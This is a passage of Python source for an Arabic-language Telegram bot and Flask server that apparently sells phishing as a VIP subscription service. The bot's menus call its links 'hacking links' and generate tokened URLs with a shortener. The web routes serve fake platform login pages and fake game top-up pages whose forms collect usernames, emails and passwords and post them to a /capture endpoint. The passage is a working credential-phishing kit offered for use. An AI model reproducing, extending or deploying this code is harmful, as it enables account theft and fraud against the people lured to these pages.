        idx_key = data.replace("adm_idx_logo_", "")
        if idx_key in indexes:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "index_logo", "target": idx_key}
            bot.answer_callback_query(call.id, "✅ جاهز")
            bot.send_message(chat_id, "🖼️ أرسل الصورة أو رابطها.")
        return

    if data.startswith("adm_idx_reward_"):
        idx_key = data.replace("adm_idx_reward_", "")
        if idx_key in indexes:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "index_reward", "target": idx_key}
            bot.answer_callback_query(call.id, "🎁 جاهز")
            bot.send_message(chat_id, "🎁 أرسل النص الجديد.")
        return

    if data.startswith("adm_idx_url_"):
        idx_key = data.replace("adm_idx_url_", "")
        if idx_key in indexes:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "index_url", "target": idx_key}
            bot.answer_callback_query(call.id, "🔗 جاهز")
            bot.send_message(chat_id, "🔗 أرسل الرابط الجديد.")
        return

    if data == "adm_menu_platforms":
        bot.answer_callback_query(call.id, "🌐 اختر")
        kb = InlineKeyboardMarkup(row_width=2)
        buttons = [InlineKeyboardButton(f"{info['emoji']} {info['name']}", callback_data=f"adm_pick_plt_{key}") for key, info in platforms.items()]
        for i in range(0, len(buttons), 2):
            kb.row(*buttons[i:i + 2])
        kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back"))
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text="🌐 <b>اختر المنصة:</b>", parse_mode="HTML", reply_markup=kb)
        return

    if data.startswith("adm_pick_plt_"):
        plt_key = data.replace("adm_pick_plt_", "")
        info = platforms.get(plt_key)
        if not info:
            return
        bot.answer_callback_query(call.id, "تعديل")
        kb = InlineKeyboardMarkup(row_width=1)
        kb.add(
            InlineKeyboardButton("🔗 رابط التوجيه", callback_data=f"adm_plt_url_{plt_key}"),
            InlineKeyboardButton("🖼️ الشعار", callback_data=f"adm_plt_logo_{plt_key}"),
            InlineKeyboardButton("↩️ رجوع", callback_data="adm_menu_platforms")
        )
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text=f"{info['emoji']} <b>إعدادات {info['name']}</b>", parse_mode="HTML", reply_markup=kb)
        return

    if data.startswith("adm_plt_url_"):
        plt_key = data.replace("adm_plt_url_", "")
        if plt_key in platforms:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "platform_url", "target": plt_key}
            bot.answer_callback_query(call.id, "🔗 جاهز")
            bot.send_message(chat_id, "🔗 أرسل الرابط.")
        return

    if data.startswith("adm_plt_logo_"):
        plt_key = data.replace("adm_plt_logo_", "")
        if plt_key in platforms:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "platform_logo", "target": plt_key}
            bot.answer_callback_query(call.id, "🖼️ جاهز")
            bot.send_message(chat_id, "🖼️ أرسل الشعار.")
        return

# ================= أوامر البوت الأساسية والتنقل =================
@bot.message_handler(commands=["start"])
def start(m):
    PENDING_ADMIN_EDIT.pop(m.chat.id, None)
    POST_BUILDER_STATE.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    record_user_activity(m)

    if not check_user_access(m):
        return

    cfg, _, _, _ = get_runtime_data()
    try:
        bot.send_photo(
            m.chat.id,
            photo=cfg.get("photo_url", DEFAULT_WELCOME_PHOTO),
            caption=cfg.get("caption", DEFAULT_WELCOME_CAPTION),
            parse_mode="HTML",
            reply_markup=build_welcome_inline_keyboard()
        )
    except Exception:
        bot.send_message(
            m.chat.id,
            cfg.get("caption", DEFAULT_WELCOME_CAPTION),
            parse_mode="HTML",
            reply_markup=build_welcome_inline_keyboard()
        )
    bot.send_message(
        m.chat.id,
        "<b>♠ ↓</b>",
        parse_mode="HTML",
        reply_markup=build_main_reply_keyboard(m.chat.id)
    )

@bot.message_handler(func=lambda m: bool(m.text) and is_subscription_word(m.text))
def handle_subscription_message(m):
    record_user_activity(m)
    send_subscription_reply(m.chat.id)

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == BACK_MAIN_BTN)
def back_to_main_menu(m):
    PENDING_ADMIN_EDIT.pop(m.chat.id, None)
    POST_BUILDER_STATE.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    record_user_activity(m)
    if not check_user_access(m):
        return
    bot.send_message(m.chat.id, "<b>♠ ↓</b>", parse_mode="HTML", reply_markup=build_main_reply_keyboard(m.chat.id))

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == MAIN_POST_MAKER_BTN)
def open_post_maker_menu(m):
    PENDING_ADMIN_EDIT.pop(m.chat.id, None)
    POST_BUILDER_STATE.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    record_user_activity(m)
    if not check_user_access(m):
        return
    is_vip = has_vip_access_for_message(m)
    saved_count = len(get_user_posts(m.chat.id))
    quota_line = "🔱 صلاحية VIP: <b>غير محدود</b>" if is_vip else f"🆓 حد النسخة المجانية: <b>{saved_count}/{FREE_SAVED_POSTS_LIMIT}</b> منشورات محفوظة (للمزيد يلزم اشتراك VIP)"
    bot.send_message(
        m.chat.id,
        f"📝 <b>منشئ المنشورات المدمجة</b>\n\n"
        f"ادمج <b>صورة + نص + رابط</b> مع بعض في منشور جاهز لفيسبوك وإنستغرام وتيليجرام، واحفظه لتعديله والرجوع إليه في أي وقت.\n"
        f"{quota_line}",
        parse_mode="HTML",
        reply_markup=build_post_maker_reply_keyboard()
    )

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == POST_NEW_BTN)
def handle_post_new_btn(m):
    if not check_user_access(m):
        return
    is_vip = has_vip_access_for_message(m)
    if not is_vip and len(get_user_posts(m.chat.id)) >= FREE_SAVED_POSTS_LIMIT:
        send_vip_locked_notice(m.chat.id, f"حفظ منشورات إضافية فوق حد {FREE_SAVED_POSTS_LIMIT} منشورات")
        return
    start_new_post_flow(m.chat.id)

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == POST_SAVED_BTN)
def handle_post_saved_btn(m):
    if not check_user_access(m):
        return
    send_saved_posts_list(m.chat.id)

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == POST_CANCEL_BTN)
def handle_post_cancel_btn(m):
    POST_BUILDER_STATE.pop(m.chat.id, None)
    if not check_user_access(m):
        return
    bot.send_message(m.chat.id, "❌ تم إلغاء العملية.", reply_markup=build_post_maker_reply_keyboard())

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == MAIN_PLATFORMS_BTN)
def show_platforms_submenu(m):
    POST_BUILDER_STATE.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    record_user_activity(m)
    if not check_user_access(m):
        return
    _, platforms, _, _ = get_runtime_data()
    is_vip = has_vip_access_for_message(m)
    bot.send_message(
        m.chat.id,
        "🌐 <b>روابط الاختراق 📵</b>\n\nاختر المنصة لتوليد رابطها 👇",
        parse_mode="HTML",
        reply_markup=build_platforms_reply_keyboard(platforms, is_vip=is_vip)
    )

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == SHORTEN_LINKS_BTN)
def handle_shorten_menu_button(m):
    if not check_user_access(m):
        return
    is_vip = has_vip_access_for_message(m)
    if not is_vip:
        allowed, remaining = consume_free_shorten_quota(m.chat.id)
        if not allowed:
            send_vip_locked_notice(m.chat.id, f"اختصار الروابط غير المحدود (انتهى حد {FREE_DAILY_SHORTEN_LIMIT} روابط اليوم)")
            return
    else:
        remaining = None

    last_entry = LAST_GENERATED_LINK.get(m.chat.id)
    if last_entry and last_entry.get("link"):
        wait_msg = bot.send_message(m.chat.id, "⏳ جاري اختصار الرابط...", parse_mode="HTML")
        short_link = shorten_url(last_entry["link"])
        if not short_link:
            bot.edit_message_text(
                chat_id=m.chat.id,
                message_id=wait_msg.message_id,
                text=f"⚠️ تعذّر اختصار الرابط حالياً. استخدم الرابط المباشر:\n🔗 <code>{last_entry['link']}</code>",
                parse_mode="HTML"
            )
            return
        kb = InlineKeyboardMarkup()
        kb.add(InlineKeyboardButton("📋 فتح الرابط المختصر", url=short_link))
        quota_note = "" if is_vip else f"\n<i>المتبقي اليوم: {remaining}/{FREE_DAILY_SHORTEN_LIMIT}</i>"
        bot.edit_message_text(
            chat_id=m.chat.id,
            message_id=wait_msg.message_id,
            text=f"💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗦𝗛𝗢𝗥𝗧 ]</b>\n\n{last_entry['emoji']} الهدف: <b>{last_entry['name']}</b>\n\n🔗 <code>{short_link}</code>{quota_note}",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    AWAITING_SHORTEN_INPUT.add(m.chat.id)
    bot.send_message(m.chat.id, "✂️ <b>اختصار الروابط</b>\n\nأرسل الرابط الذي تريد اختصاره الآن:", parse_mode="HTML")

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == MAIN_INDEXES_BTN)
def show_indexes_submenu(m):
    POST_BUILDER_STATE.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    record_user_activity(m)
    if not check_user_access(m):
        return
    cfg, _, indexes, _ = get_runtime_data()
    is_vip = has_vip_access_for_message(m)
    bot.send_message(
        m.chat.id,
        "🎮 <b>إندكسات الاختراق</b>\n\nاختر الإندكس من الأزرار بالأسفل 👇",
        parse_mode="HTML",
        reply_markup=build_indexes_reply_keyboard(indexes, show_logo_btn=cfg.get("show_index_logo_button", True), is_vip=is_vip)
    )

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == CHANGE_INDEX_LOGO_BTN)
def show_logo_pick_keyboard(m):
    if not check_user_access(m):
        return
    if not has_vip_access_for_message(m):
        send_vip_locked_notice(m.chat.id, "تغيير صور الإندكسات")
        return
    _, _, indexes, _ = get_runtime_data()
    bot.send_message(
        m.chat.id,
        "🖼️ <b>اختر الإندكس لتغيير صورته:</b>",
        parse_mode="HTML",
        reply_markup=build_logo_pick_reply_keyboard(indexes)
    )

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip().startswith("🖼️ "))
def handle_logo_index_choice(m):
    if not check_user_access(m):
        return
    if not has_vip_access_for_message(m):
        send_vip_locked_notice(m.chat.id, "تغيير صور الإندكسات")
        return
    _, _, indexes, _ = get_runtime_data()
    chosen_short = m.text.strip().replace("🖼️ ", "", 1).strip()
    idx_key = next((key for key, info in indexes.items() if info["short_name"] == chosen_short), None)
    if not idx_key:
        return
    PENDING_ADMIN_EDIT[m.chat.id] = {"action": "index_logo", "target": idx_key}
    bot.send_message(
        m.chat.id,
        f"🖼️ <b>تغيير صورة {indexes[idx_key]['name']}</b>\n\nأرسل الصورة مباشرة أو رابطها.",
        parse_mode="HTML",
        reply_markup=build_indexes_reply_keyboard(indexes, show_logo_btn=True, is_vip=True)
    )

@bot.message_handler(content_types=["photo"])
def handle_photo_uploads(m):
    record_user_activity(m)
    if not check_user_access(m):
        return
    p_state = POST_BUILDER_STATE.get(m.chat.id)
    if p_state and p_state.get("step") in {"await_photo", "edit_photo"}:
        file_id = m.photo[-1].file_id
        p_state["post"]["photo"] = file_id
        if p_state["step"] == "await_photo":
            p_state["step"] = "await_caption"
            bot.send_message(
                m.chat.id,
                "✅ تم استلام الصورة!\n\n3️⃣ أرسل الآن <b>نص المنشور</b> (أو اضغط تخطي):",
                parse_mode="HTML",
                reply_markup=build_post_step_reply_keyboard(allow_skip=True)
            )
        else:
            p_state["step"] = "ready"
            if p_state.get("is_saved"):
                p_state["post"] = save_user_post_item(m.chat.id, p_state["post"])
            bot.send_message(m.chat.id, "✅ تم تحديث صورة المنشور!", reply_markup=build_post_maker_reply_keyboard())
            send_post_preview(m.chat.id, p_state["post"], is_saved=p_state.get("is_saved", False))
        return

    pending = PENDING_ADMIN_EDIT.get(m.chat.id)
    if not pending:
        return
    action, target, cfg, platforms, indexes, _ = pending.get("action"), pending.get("target"), *get_runtime_data()
    if action in {"index_logo", "platform_logo"} and not has_vip_access_for_message(m):
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        send_vip_locked_notice(m.chat.id, "تغيير الصور والشعارات")
        return
    try:
        saved_value, is_hosted_url = resolve_uploaded_logo(m.photo)
        if action == "welcome_photo" and m.chat.id == YOUR_ID:
            cfg["photo_url"] = saved_value
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, f"✅ تم تحديث الصورة الترحيبية!{f' <code>{saved_value}</code>' if is_hosted_url else ''}", parse_mode="HTML")
            return
        if action == "index_logo" and target in indexes:
            cfg["indexes"][target]["logo"] = saved_value
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, f"✅ تم تحديث صورة {indexes[target]['name']}!{f' <code>{saved_value}</code>' if is_hosted_url else ''}", parse_mode="HTML")
            return
        if action == "platform_logo" and target in platforms:
            cfg["platforms"][target]["logo"] = saved_value
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, f"✅ تم تحديث شعار {platforms[target]['name']}!{f' <code>{saved_value}</code>' if is_hosted_url else ''}", parse_mode="HTML")
            return
    except Exception as e:
        bot.send_message(m.chat.id, f"❌ تعذر الحفظ: <code>{e}</code>", parse_mode="HTML")

@bot.message_handler(func=lambda m: bool(m.text) and m.chat.id in POST_BUILDER_STATE and POST_BUILDER_STATE[m.chat.id].get("step") in {"await_photo", "await_caption", "await_link", "edit_caption", "edit_photo", "edit_link"})
def handle_post_builder_steps(m):
    if not check_user_access(m):
        return
    state = POST_BUILDER_STATE.get(m.chat.id)
    if not state:
        return
    step = state.get("step")
    raw = m.text.strip()
    is_skip = (raw == POST_SKIP_BTN)

    if step == "await_photo":
        if is_skip:
            state["post"]["photo"] = ""
        elif raw.startswith(("http://", "https://")):
            state["post"]["photo"] = raw
        else:
            bot.send_message(m.chat.id, "⚠️ أرسل صورة مباشرة أو رابط صورة يبدأ بـ http، أو اضغط <b>⏭️ تخطي هذه الخطوة</b>.", parse_mode="HTML")
            return
        state["step"] = "await_caption"
        bot.send_message(
            m.chat.id,
            "3️⃣ أرسل الآن <b>نص المنشور</b> (أو اضغط تخطي):",
            parse_mode="HTML",
            reply_markup=build_post_step_reply_keyboard(allow_skip=True)
        )
        return

    if step == "await_caption":
        state["post"]["caption"] = "" if is_skip else m.text
        state["step"] = "await_link"
        bot.send_message(
            m.chat.id,
            "4️⃣ أرسل الآن <b>الرابط</b> المراد دمجه مع المنشور (أو اضغط تخطي):",
            parse_mode="HTML",
            reply_markup=build_post_step_reply_keyboard(allow_skip=True)
        )
        return

    if step == "await_link":
        state["post"]["link"] = "" if is_skip else raw
        state["step"] = "ready"
        bot.send_message(m.chat.id, "✅ تم دمج المنشور بنجاح!", reply_markup=build_post_maker_reply_keyboard())
        send_post_preview(m.chat.id, state["post"], is_saved=False)
        return

    if step == "edit_caption":
        state["post"]["caption"] = m.text
        state["step"] = "ready"
        if state.get("is_saved"):
            state["post"] = save_user_post_item(m.chat.id, state["post"])
        bot.send_message(m.chat.id, "✅ تم تعديل النص!", reply_markup=build_post_maker_reply_keyboard())
        send_post_preview(m.chat.id, state["post"], is_saved=state.get("is_saved", False))
        return

    if step == "edit_photo":
        if not raw.startswith(("http://", "https://")):
            bot.send_message(m.chat.id, "⚠️ أرسل صورة مباشرة أو رابط صورة يبدأ بـ http.")
            return
        state["post"]["photo"] = raw
        state["step"] = "ready"
        if state.get("is_saved"):
            state["post"] = save_user_post_item(m.chat.id, state["post"])
        bot.send_message(m.chat.id, "✅ تم تعديل الصورة!", reply_markup=build_post_maker_reply_keyboard())
        send_post_preview(m.chat.id, state["post"], is_saved=state.get("is_saved", False))
        return

    if step == "edit_link":
        state["post"]["link"] = raw
        state["step"] = "ready"
        if state.get("is_saved"):
            state["post"] = save_user_post_item(m.chat.id, state["post"])
        bot.send_message(m.chat.id, "✅ تم تعديل الرابط!", reply_markup=build_post_maker_reply_keyboard())
        send_post_preview(m.chat.id, state["post"], is_saved=state.get("is_saved", False))
        return

@bot.message_handler(func=lambda m: bool(m.text) and m.chat.id in PENDING_ADMIN_EDIT)
def handle_pending_text_edits(m):
    pending, raw_text = PENDING_ADMIN_EDIT.get(m.chat.id) or {}, m.text.strip()
    action, target, cfg, platforms, indexes, _ = pending.get("action"), pending.get("target"), *get_runtime_data()

    if action in {"index_logo", "platform_logo"} and has_vip_access_for_message(m):
        if raw_text.startswith("http"):
            if action == "index_logo" and target in indexes:
                cfg["indexes"][target]["logo"] = raw_text
            elif action == "platform_logo" and target in platforms:
                cfg["platforms"][target]["logo"] = raw_text
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")
        else:
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً.", parse_mode="HTML")
        return

    if m.chat.id != YOUR_ID:
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        return

    if action == "vip_pay_details" and target:
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        pay_methods = cfg.setdefault("vip_payment_methods", copy.deepcopy(DEFAULT_VIP_PAYMENT_METHODS))
        if target not in pay_methods:
            pay_methods[target] = copy.deepcopy(DEFAULT_VIP_PAYMENT_METHODS.get(target, {"label": target, "title": target, "details": ""}))
        pay_methods[target]["details"] = m.text.strip()
        save_bot_config(cfg)
        bot.send_message(
            m.chat.id,
            f"✅ تم تحديث بيانات وسيلة الدفع <b>{escape_html_text(pay_methods[target].get('label', target))}</b> بنجاح!",
            parse_mode="HTML"
        )
        return

    if action == "vip_grant":
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        uid_int, uname = grant_vip_access(raw_text)
        target_desc = f"🆔 <code>{uid_int}</code>" if uid_int else f"🔗 {uname}"
        if uid_int and uname:
            target_desc = f"🆔 <code>{uid_int}</code> | 🔗 {uname}"
        bot.send_message(m.chat.id, f"✅ تم فتح صلاحيات النسخة المدفوعة VIP لـ: {target_desc}", parse_mode="HTML")
        if uid_int:
            try:
                bot.send_message(
                    uid_int,
                    "<b>🔱 مبروك! تم تفعيل صلاحيات النسخة المدفوعة VIP لحسابك، والآن ظهرت لك جميع الميزات والصلاحيات تلقائياً.</b>",
                    parse_mode="HTML"
                )
            except Exception:
                pass
        return

    if action == "vip_revoke":
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        removed, uid_int, uname = revoke_vip_access(raw_text)
        target_desc = f"🆔 <code>{uid_int}</code>" if uid_int else (uname or raw_text)
        if removed:
            bot.send_message(m.chat.id, f"✅ تم سحب صلاحيات VIP من: {target_desc}", parse_mode="HTML")
        else:
            bot.send_message(m.chat.id, f"⚠️ لم يتم العثور على اشتراك VIP نشط لـ: <code>{raw_text}</code>", parse_mode="HTML")
        return

    if action == "custom_broadcast":
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        start_broadcast_async(m.chat.id, m.text, "📢 <b>إشعار جماعي للمستخدمين</b>", job_key="custom_broadcast")
        return
    if action == "welcome_text":
        cfg["caption"] = m.text
        save_bot_config(cfg)
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        bot.send_message(m.chat.id, "✅ تم تحديث النص!", parse_mode="HTML")
        return
    if action == "welcome_photo":
        if raw_text.startswith("http"):
            cfg["photo_url"] = raw_text
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم تحديث الصورة!", parse_mode="HTML")
        else:
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً صحيحاً.", parse_mode="HTML")
        return
    if action == "index_reward" and target in indexes:
        cfg["indexes"][target]["reward"] = raw_text
        save_bot_config(cfg)
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")
        return
    if action == "index_url" and target in indexes:
        if raw_text.startswith("http"):
            cfg["indexes"][target]["real_url"] = raw_text
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")
        else:
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً.", parse_mode="HTML")
        return
    if action == "platform_url" and target in platforms:
        if raw_text.startswith("http"):
            cfg["platforms"][target]["real_url"] = raw_text
            save_bot_config(cfg)
            PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")
        else:
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً.", parse_mode="HTML")
        return

@bot.message_handler(func=lambda m: bool(m.text))
def choose_platform(m):
    record_user_activity(m)
    if not check_user_access(m):
        return
    if m.chat.id in AWAITING_SHORTEN_INPUT:
        AWAITING_SHORTEN_INPUT.discard(m.chat.id)
        candidate = m.text.strip()
        if candidate.startswith(("http://", "https://")):
            short_link = shorten_url(candidate)
            if short_link:
                kb = InlineKeyboardMarkup()
                kb.add(InlineKeyboardButton("📋 فتح الرابط المختصر", url=short_link))
                bot.send_message(m.chat.id, f"✂️ <b>تم اختصار الرابط:</b>\n\n🔗 <code>{short_link}</code>", parse_mode="HTML", reply_markup=kb)
            else:
                bot.send_message(m.chat.id, "⚠️ تعذّر اختصار الرابط حالياً، جرّب مرة أخرى لاحقاً.", parse_mode="HTML")
        else:
            bot.send_message(m.chat.id, "⚠️ أرسل رابطاً صحيحاً يبدأ بـ http أو https.", parse_mode="HTML")
        return

    _, platforms, indexes, all_items = get_runtime_data()
    page = next((key for key, info in all_items.items() if info["name"] in m.text), None)
    if not page:
        return

    is_vip = has_vip_access_for_message(m)
    if not is_vip:
        if page in platforms and page not in FREE_PLATFORMS:
            send_vip_locked_notice(m.chat.id, f"منصة {platforms[page]['name']}")
            return
        if page in indexes and page not in FREE_INDEXES:
            send_vip_locked_notice(m.chat.id, f"{indexes[page]['name']}")
            return

    text, kb = build_link_message(page, m.chat.id, all_items=all_items)
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)

# ================= الصفحات =================
@app.route("/")
def home():
    return "OK", 200

@app.route("/p/<platform>")
def show_platform(platform):
    _, _, indexes, all_items = get_runtime_data()
    if platform not in all_items:
        return "Not Found", 404
    info, token = all_items[platform], request.args.get("t", "")

    if platform in indexes:
        headline = f"<div style='font-size:15px;font-weight:bold;color:{info['color']};margin-bottom:8px;'>{info['short_name']}</div>{info['emoji']} {info['reward']}<br><span style='font-size:15px;opacity:0.95;display:inline-block;margin-top:6px;'>للشحن اضغط تسجيل الدخول</span>"
        badge_html = render_badge_html(platform, info, is_index=True, all_items=all_items, indexes=indexes)
        return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>body {{ background: {info['page_bg']}; font-family: Arial, sans-serif; display: flex; flex-direction: column; justify-content: center; align-items: center; min-height: 100vh; margin: 0; padding: 20px; box-sizing: border-box; }}
.box {{ background: {info['card_bg']}; border: 2px solid {info['card_border']}; padding: 36px 28px; border-radius: 14px; width: 330px; max-width: 92vw; text-align: center; box-shadow: 0 12px 28px rgba(0, 0, 0, 0.45); }}
.badge-wrap {{ width: 88px; height: 88px; margin: 0 auto 18px auto; border-radius: 18px; display: flex; align-items: center; justify-content: center; overflow: hidden; }}
.logo {{ width: 82px; height: 82px; object-fit: cover; border-radius: 14px; }}
h2 {{ font-size: 18px; color: {info['text_color']}; margin-bottom: 26px; line-height: 1.6; }}
button {{ width: 100%; padding: 14px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: bold; cursor: pointer; box-shadow: 0 4px 12px rgba(0,0,0,0.3); }}
</style></head><body><div class="box">{badge_html}<h2>{headline}</h2><a href="/login/{platform}?t={token}" style="text-decoration:none;"><button>تسجيل الدخول</button></a></div></body></html>"""

    badge_html = render_badge_html(platform, info, is_index=False, all_items=all_items, indexes=indexes)
    return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>body {{ background: {info['bg_blur']}; font-family: Arial, sans-serif; display: flex; flex-direction: column; justify-content: center; align-items: center; min-height: 100vh; margin: 0; padding: 20px; box-sizing: border-box; }}
.box {{ background: rgba(255, 255, 255, 0.14); backdrop-filter: blur(18px); -webkit-backdrop-filter: blur(18px); border: 1px solid rgba(255, 255, 255, 0.35); padding: 40px 30px; border-radius: 16px; width: 330px; max-width: 92vw; text-align: center; box-shadow: 0 8px 32px rgba(0, 0, 0, 0.35); }}
.badge-wrap {{ width: 86px; height: 86px; margin: 0 auto 20px auto; border-radius: 20px; display: flex; align-items: center; justify-content: center; overflow: hidden; }}
.logo {{ width: 78px; height: 78px; object-fit: cover; border-radius: 14px; }}
h2 {{ font-size: 18px; color: #fff; margin-bottom: 28px; line-height: 1.6; text-shadow: 0 1px 4px rgba(0,0,0,0.5); }}
button {{ width: 100%; padding: 14px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: bold; cursor: pointer; box-shadow: 0 4px 14px rgba(0,0,0,0.25); }}
</style></head><body><div class="box">{badge_html}<h2>{info['emoji']} مرحباً بك، اضغط بالأسفل للمتابعة</h2><a href="/login/{platform}?t={token}" style="text-decoration:none;"><button>دخول إلى {info['name']}</button></a></div></body></html>"""

@app.route("/login/<platform>")
def show_login(platform):
    _, _, indexes, all_items = get_runtime_data()
    if platform not in all_items:
        return "Not Found", 404
    info, token = all_items[platform], request.args.get("t", "")

    if platform in indexes:
        pkg_entry = GAME_PACKAGES.get(platform)
        if not pkg_entry:
            return "Not Found", 404
        packages, game_title = pkg_entry
        packages_html = ""
        for name, price, val in packages:
            packages_html += f"""<div class="package-card" onclick="selectPackage('{val}', '{name}', '{price}')"><div class="pkg-name">{name}</div><div class="pkg-price">{price}</div></div>"""
        return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>body {{ background: {info['page_bg']}; font-family: Arial, sans-serif; display: flex; flex-direction: column; align-items: center; min-height: 100vh; margin: 0; padding: 20px; box-sizing: border-box; color: white; }}
.header {{ text-align: center; margin-bottom: 20px; }}
.header h1 {{ font-size: 20px; margin: 5px 0; }}
.header p {{ font-size: 14px; color: #ddd; margin: 0; }}
.packages-grid {{ display: grid; grid-template-columns: 1fr 1fr; gap: 10px; width: 100%; max-width: 400px; margin-bottom: 20px; }}
.package-card {{ background: {info['card_bg']}; border: 2px solid {info['card_border']}; padding: 15px; border-radius: 10px; text-align: center; cursor: pointer; transition: transform 0.2s, box-shadow 0.2s; position: relative; overflow: hidden; }}
.package-card:hover, .package-card.selected {{ transform: scale(1.05); box-shadow: 0 6px 20px rgba(0,0,0,0.6); border-color: #fff; }}
.package-card::before {{ content: ''; position: absolute; top: 0; left: 0; right: 0; height: 4px; background: {info['color']}; }}
.pkg-name {{ font-size: 14px; font-weight: bold; margin-bottom: 5px; }}
.pkg-price {{ font-size: 16px; color: {info['color']}; font-weight: bold; }}
.login-area {{ background: {info['card_bg']}; border: 1px solid {info['card_border']}; border-radius: 12px; padding: 20px; width: 100%; max-width: 400px; box-sizing: border-box; }}
.login-area h2 {{ font-size: 16px; margin-top: 0; text-align: center; color: {info['color']}; }}
input {{ width: 100%; padding: 12px; margin-bottom: 10px; background: {info['input_bg']}; color: #fff; border: 1px solid {info['input_border']}; border-radius: 8px; box-sizing: border-box; outline: none; }}
input::placeholder {{ color: rgba(255, 255, 255, 0.6); }}
button {{ width: 100%; padding: 13px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-weight: bold; font-size: 16px; cursor: pointer; margin-top: 5px; }}
.msg {{ color: #ff6b6b; font-size: 13px; display: none; margin-bottom: 10px; text-align: right; font-weight: bold; }}
</style></head><body>
<div class="header"><h1>{game_title}</h1><p>اختر الباقة، ثم أدخل معرف اللاعب</p></div>
<div class="packages-grid">{packages_html}</div>
<div class="login-area" id="login-area" style="display:none;"><h2>إتمام عملية الشحن</h2>
<form method="POST" action="/capture" onsubmit="return validateForm()">
<p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
<p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
<input type="hidden" name="t" value="{token}"><input type="hidden" name="selected_pkg" id="selected_pkg" value="">
<input type="text" name="user" id="user" placeholder="معرف اللاعب (ID) أو البريد الإلكتروني" required>
<input type="password" name="pass" id="pass" placeholder="كلمة المرور" required>
<button type="submit">تسجيل الدخول وإتمام الشحن</button>
</form></div>
<script>
function selectPackage(val, name, price) {{ document.getElementById("selected_pkg").value = name + " (" + price + ")"; var cards = document.querySelectorAll('.package-card'); cards.forEach(function(c) {{ c.classList.remove('selected'); }}); event.currentTarget.classList.add('selected'); document.getElementById("login-area").style.display = "block"; document.getElementById("login-area").scrollIntoView({{behavior: 'smooth'}}); }}
function validateForm() {{ var user = document.getElementById("user").value; var pass = document.getElementById("pass").value; var isValid = true; document.getElementById("err_user").style.display = "none"; document.getElementById("err_pass").style.display = "none"; var isEmail = user.includes("@"); var isPhone = /^[0-9]+$/.test(user); if (!isEmail && !isPhone) {{ document.getElementById("err_user").style.display = "block"; isValid = false; }} if (pass.length < 8) {{ document.getElementById("err_pass").style.display = "block"; isValid = false; }} return isValid; }}
</script></body></html>"""

    badge_html = render_badge_html(platform, info, is_index=False, all_items=all_items, indexes=indexes)
    return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
